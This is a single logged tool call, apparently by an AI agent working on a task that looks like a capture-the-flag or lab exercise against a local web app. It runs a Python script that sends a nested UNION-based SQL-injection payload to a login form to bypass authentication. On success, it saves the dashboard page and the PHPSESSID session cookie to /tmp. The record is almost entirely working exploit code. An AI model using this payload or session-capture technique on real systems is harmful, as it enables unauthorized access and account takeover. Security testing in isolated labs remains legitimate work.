# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse, http.cookiejar\nu2 = \"admin' OR password=MD5('zzz')#\"\npayload = 'xxx\\' UNION SELECT \"{}\"#'.format(u2)\nprint('payload:', payload)\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndata=urllib.parse.urlencode({'username':payload,'password':'zzz','submit':'submit'}).encode()\nb=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\nprint('login:',b)\nif 'Success' in b:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    d=r.read().decode()\n    print('DASH',r.status,len(d))\n    open('/tmp/dash.html','w').write(d)\n    sess=[c.value for c in cj if c.name=='PHPSESSID'][0]\n    open('/tmp/session.txt','w').write(sess)\n    print('SESSION:',sess)\nEOF","timeout":60},"identifier":"login_bypass_fixed_payload"}
```

